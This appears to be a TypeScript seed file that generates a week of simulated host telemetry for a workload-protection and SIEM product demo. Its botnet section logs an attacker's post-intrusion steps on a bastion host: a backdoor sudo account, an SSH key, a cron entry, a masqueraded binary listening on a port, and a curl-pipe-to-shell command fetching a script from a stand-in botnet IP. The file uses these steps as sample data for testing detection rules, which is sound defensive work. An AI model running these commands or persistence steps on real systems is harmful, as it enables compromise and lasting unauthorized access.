/**
 * Demo data for workload protection: a week of what the agent saw on the machines of the Cloud SIEM
 * story (demo-siem.ts) and on the databases. On bastion-1 it ends with what the SSH botnet left
 * behind after it had guessed a password. The events have the form in which the agent sends them.
 */
import { createHash } from 'node:crypto';
import { inArray } from 'drizzle-orm';
import { siemRules } from '../src/db/schema';
import { runRuleNow } from '../src/security/siem/engine';
import { datadogLog } from '../src/telemetry/intake/datadog';
import { writeLogs } from '../src/telemetry/logs/store';
import type { LogInput } from '../src/telemetry/types';
import type { DemoSeed } from './demo-kit';

const SEC = 1000;
const MIN = 60 * SEC;
const HOUR = 60 * MIN;
const DAY = 24 * HOUR;
const BOTNET = '198.51.100.77';
const USERS: Record<string, number> = { root: 0, 'www-data': 33, postgres: 105, batch: 998, ubuntu: 1000, sysupdate: 1001, ada: 1002, grace: 1003, alan: 1004 };

type Json = Record<string, unknown>;

interface Machine {
  name: string;
  role: 'bastion' | 'web' | 'batch' | 'database';
  /** Reads the audit log of the kernel, so it sees every program. */
  audit?: boolean;
  running: number;
  files: number;
}

const MACHINES: Machine[] = [
  { name: 'bastion-1', role: 'bastion', audit: true, running: 121, files: 1964 },
  { name: 'web-1', role: 'web', audit: true, running: 164, files: 1871 },
  { name: 'web-2', role: 'web', audit: true, running: 162, files: 1871 },
  { name: 'web-3', role: 'web', audit: true, running: 166, files: 1871 },
  { name: 'batch-2', role: 'batch', running: 109, files: 1702 },
  { name: 'pg-primary-1', role: 'database', running: 187, files: 1655 },
  { name: 'pg-replica-1', role: 'database', running: 158, files: 1655 },
];
const BASTION = MACHINES[0]!;
const WEBS = MACHINES.filter((m) => m.role === 'web');

/** A number that is always the same for the same text. */
const numberOf = (text: string, below: number) => createHash('sha1').update(text).digest().readUInt32BE(0) % below;
const checksum = (text: string) => createHash('sha256').update(text).digest('hex');

const event = (m: Machine, at: number, message: string, attributes: Json): LogInput =>
  datadogLog({ message, ...attributes, ddsource: 'workload', hostname: m.name, ddtags: `env:production,service:host,opsvorn_agent:true,role:${m.role}`, status: 'info', timestamp: at }, {}, at);

interface Program {
  file: string;
  command: string;
  user: string;
  /** The program that started it, then the one before that, and so on. */
  from: string[];
  more?: Json;
  extra?: Json;
}

function started(m: Machine, at: number, p: Program): LogInput {
  const name = p.file.split('/').at(-1)!;
  const pid = 2000 + numberOf(`${m.name} ${at} ${p.command}`, 60_000);
  return event(m, at, `${name} started by ${p.from[0]} as ${p.user}: ${p.command}`, {
    evt: { name: 'process_start', category: 'process' },
    process: { name, executable: p.file, command_line: p.command, pid, parent_pid: pid - 3, parent_name: p.from[0], ancestors: p.from, terminal: p.from.includes('sshd'), ...p.more },
    usr: { name: p.user, id: USERS[p.user], ...(p.from.includes('sudo') && { login: 'ubuntu' }) },
    ...p.extra,
  });
}

function fileChange(m: Machine, at: number, what: 'create' | 'write', path: string, kind: string, more: { size?: number; mode?: string; owner?: string } = {}): LogInput {
  const size = more.size ?? 800;
  const facts = { mode: more.mode ?? '0644', owner: more.owner ?? 'root', group: more.owner ?? 'root' };
  return event(m, at, `${path} was ${what === 'create' ? 'created' : 'changed'}`, {
    evt: { name: `file_${what}`, category: 'file' },
    file: { path, kind, sha256: checksum(`${path} ${at}`), size, ...facts, ...(what === 'write' && { before: { sha256: checksum(path), size: size - 41, ...facts } }) },
  });
}

const listens = (m: Machine, at: number, name: string, command: string, port: number, user = 'root'): LogInput =>
  event(m, at, `${name} waits for connections at 0.0.0.0:${port}`, {
    evt: { name: 'listen', category: 'network' },
    network: { local: { ip: '0.0.0.0', port }, reach: 'network' },
    process: { name, command_line: command, pid: 2000 + numberOf(`${m.name} ${port}`, 60_000) },
    usr: { name: user, id: USERS[user] },
  });

const report = (m: Machine, at: number): LogInput =>
  event(m, at, `Watching ${m.running} programs and ${m.files} files`, {
    evt: { name: 'workload_report', category: 'agent' },
    workload: {
      programs: 3 + numberOf(`${m.name} ${at}`, 9), repeated: 12 + numberOf(`${at}`, 30), skipped: 0, ended_unseen: m.audit ? 0 : numberOf(`${at} ${m.name}`, 4),
      running: m.running, files: m.files, method: m.audit ? 'audit' : 'proc', rights: 'all', seconds: 300, kernel: '6.8.0-1021-aws',
    },
  });

/** What the machine does by itself, again and again. The agent tells the same start once in ten minutes. */
const ROUTINE: Record<Machine['role'], Program[]> = {
  bastion: [
    { file: '/usr/sbin/logrotate', command: '/usr/sbin/logrotate /etc/logrotate.conf', user: 'root', from: ['cron', 'systemd'] },
    { file: '/usr/bin/run-parts', command: 'run-parts --report /etc/cron.hourly', user: 'root', from: ['cron', 'systemd'] },
  ],
  web: [{ file: '/usr/bin/php8.2', command: '/usr/bin/php8.2 /var/www/acme-shop/cron.php schedule:run', user: 'www-data', from: ['cron', 'systemd'], extra: { repeated: 1 } }],
  batch: [
    { file: '/usr/bin/python3.12', command: '/usr/bin/python3 /opt/acme/jobs/reconcile_orders.py --since 2h', user: 'batch', from: ['cron', 'systemd'] },
    { file: '/usr/bin/python3.12', command: '/usr/bin/python3 /opt/acme/jobs/export_invoices.py', user: 'batch', from: ['cron', 'systemd'] },
  ],
  database: [{ file: '/usr/bin/pgbackrest', command: 'pgbackrest --stanza=shop archive-push pg_wal/%p', user: 'postgres', from: ['postgres', 'systemd'], extra: { repeated: 6 } }],
};

/** What people type on the bastion on a working day. */
const TYPED: [who: string, file: string, command: string][] = [
  ['grace', '/usr/bin/kubectl', 'kubectl -n shop get pods'],
  ['alan', '/usr/bin/psql', 'psql -h pg-replica-1 shop'],
  ['ada', '/usr/bin/journalctl', 'journalctl -u nginx --since "1 hour ago"'],
  ['grace', '/usr/bin/kubectl', 'kubectl -n shop logs deploy/checkout-api --tail 200'],
  ['alan', '/usr/bin/less', 'less /var/log/ansible/deploy.log'],
];

const grid = (from: number, to: number, step: number, offset = 0) => {
  const out: number[] = [];
  for (let t = Math.ceil((from - offset) / step) * step + offset; t < to; t += step) out.push(t);
  return out;
};

/** The ordinary week, for the time from `from` up to `to`. */
function ordinary(from: number, to: number, dense: number): LogInput[] {
  const logs: LogInput[] = [];
  for (const m of MACHINES) {
    const own = numberOf(m.name, 4 * MIN);
    const often = (step: number, seldom: number, offset: number) => [...grid(from, Math.min(to, dense), seldom, offset), ...grid(Math.max(from, dense), to, step, offset)];
    for (const t of often(5 * MIN, HOUR, own)) logs.push(report(m, t));
    ROUTINE[m.role].forEach((p, i) => {
      for (const t of often((m.role === 'bastion' ? 60 : 10) * MIN, 2 * HOUR, own + i * 97 * SEC)) logs.push(started(m, t, p));
    });
  }
  for (const [i, t] of grid(from, to, 90 * MIN, 17 * MIN).entries()) {
    const hour = new Date(t).getUTCHours();
    if (hour < 13 || hour > 23 || [0, 6].includes(new Date(t).getUTCDay())) continue;
    const [who, file, command] = TYPED[(i + new Date(t).getUTCDate()) % TYPED.length]!;
    logs.push(started(BASTION, t, { file: '/usr/bin/bash', command: '-bash', user: who, from: ['sshd', 'systemd'] }));
    logs.push(started(BASTION, t + 40 * SEC, { file, command, user: who, from: ['bash', 'sshd', 'systemd'] }));
  }
  // A release: Ansible writes the settings of the shop, which are on the agent's own list, and reloads PHP.
  for (const t of grid(from, to, 8 * HOUR, 3 * HOUR + 11 * MIN)) {
    logs.push(started(BASTION, t, { file: '/usr/bin/ansible-playbook', command: 'ansible-playbook -i production deploy.yml', user: 'ubuntu', from: ['bash', 'sshd', 'systemd'] }));
    WEBS.forEach((m, i) => {
      const at = t + (i + 1) * 25 * SEC;
      logs.push(fileChange(m, at, 'write', '/etc/nginx/conf.d/shop.conf', 'own', { size: 2310 }));
      logs.push(started(m, at + 4 * SEC, { file: '/usr/bin/systemctl', command: 'systemctl reload php8.2-fpm', user: 'root', from: ['python3', 'sudo', 'sshd'] }));
    });
  }
  // The updates of the week.
  for (const t of grid(from, to, 7 * DAY, 5 * DAY + 4 * HOUR + 10 * MIN)) {
    for (const [i, m] of MACHINES.entries()) {
      const at = t + i * 6 * MIN;
      logs.push(started(m, at, { file: '/usr/bin/apt-get', command: 'apt-get -y upgrade', user: 'root', from: ['apt.systemd.dai', 'systemd'] }));
      const paths = ['/usr/bin/openssl', '/usr/bin/curl', '/usr/bin/c_rehash', '/usr/sbin/sshd', '/usr/bin/ssh', '/usr/bin/scp', '/usr/bin/sftp', '/usr/bin/ssh-keygen'];
      logs.push(event(m, at + 90 * SEC, 'A package manager changed 38 files', { evt: { name: 'package_update', category: 'file' }, files: { count: 38, paths }, package_update: true }));
      logs.push(listens(m, at + 2 * MIN, 'node_exporter', '/usr/local/bin/node_exporter', 9100));
    }
  }
  return logs;
}

/** What followed the guessed password (demo-siem.ts): an account, a key, a job and a program that waits for orders. */
function botnet(now: number): LogInput[] {
  const at = (minutes: number) => now + minutes * MIN;
  const shell = ['bash', 'sudo', 'bash', 'sshd', 'systemd'];
  return [
    started(BASTION, at(-43), { file: '/usr/bin/bash', command: '-bash', user: 'ubuntu', from: ['sshd', 'systemd'] }),
    started(BASTION, at(-42.5), { file: '/usr/sbin/useradd', command: '/usr/sbin/useradd -m -s /bin/bash -G sudo sysupdate', user: 'root', from: ['sudo', 'bash', 'sshd', 'systemd'] }),
    ...['/etc/passwd', '/etc/shadow', '/etc/group'].map((path) => fileChange(BASTION, at(-42.4), 'write', path, 'accounts', { size: 2204 })),
    fileChange(BASTION, at(-41.8), 'create', '/home/sysupdate/.ssh/authorized_keys', 'login', { size: 402, mode: '0600', owner: 'sysupdate' }),
    started(BASTION, at(-40.7), { file: '/usr/bin/bash', command: '/bin/bash', user: 'root', from: ['sudo', 'bash', 'sshd', 'systemd'] }),
    started(BASTION, at(-40.2), { file: '/usr/bin/dash', command: `sh -c "curl -fsSL http://${BOTNET}/i.sh | sh"`, user: 'root', from: shell }),
    started(BASTION, at(-40.1), { file: '/usr/bin/curl', command: `curl -fsSL http://${BOTNET}/i.sh`, user: 'root', from: ['sh', ...shell] }),
    fileChange(BASTION, at(-39.9), 'create', '/var/spool/cron/crontabs/sysupdate', 'startup', { size: 64, mode: '0600', owner: 'sysupdate' }),
    started(BASTION, at(-39.8), { file: '/tmp/.X11/kswapd1', command: '/tmp/.X11/kswapd1 --quiet', user: 'root', from: ['sh', ...shell], more: { from_temp: true } }),
    listens(BASTION, at(-39.7), 'kswapd1', '/tmp/.X11/kswapd1 --quiet', 4443),
  ];
}

const FIRED = ['workload-accounts-changed', 'workload-downloaded-script', 'workload-cron-changed', 'workload-temporary-program', 'workload-new-port'];

export const seed: DemoSeed = async (kit) => {
  const { ctx } = kit;
  const now = kit.start;
  const logs = [...ordinary(now - 7 * DAY, now, now - DAY), ...botnet(now)].sort((a, b) => a.timestamp - b.timestamp);
  for (let i = 0; i < logs.length; i += 1000) await writeLogs(ctx, logs.slice(i, i + 1000));

  const rules = await ctx.db.select({ id: siemRules.id, key: siemRules.key }).from(siemRules).where(inArray(siemRules.key, FIRED));
  for (const rule of rules) {
    const run = await runRuleNow(ctx, rule.id, { since: now - 45 * MIN, now: now - 38 * MIN });
    if (!run.signalsCreated) kit.log(`Workload protection demo: ${rule.key} raised nothing ${run.error ?? ''}`);
  }
  if (rules.length < FIRED.length) kit.log(`Workload protection demo: only ${rules.length} of ${FIRED.length} rules exist`);

  let timer: NodeJS.Timeout | undefined;
  let last = now;
  return {
    lines: [`Workloads:    ${MACHINES.length} machines watched, with what a botnet did on bastion-1 (/workload-security)`],
    start: () => {
      timer = setInterval(() => {
        const until = Date.now();
        const next = ordinary(last, until, 0);
        last = until;
        if (next.length) void writeLogs(ctx, next).catch((err: Error) => kit.log(`Workload protection demo: ${err.message}`));
      }, MIN);
      timer.unref();
    },
    stop: () => clearInterval(timer),
  };
};
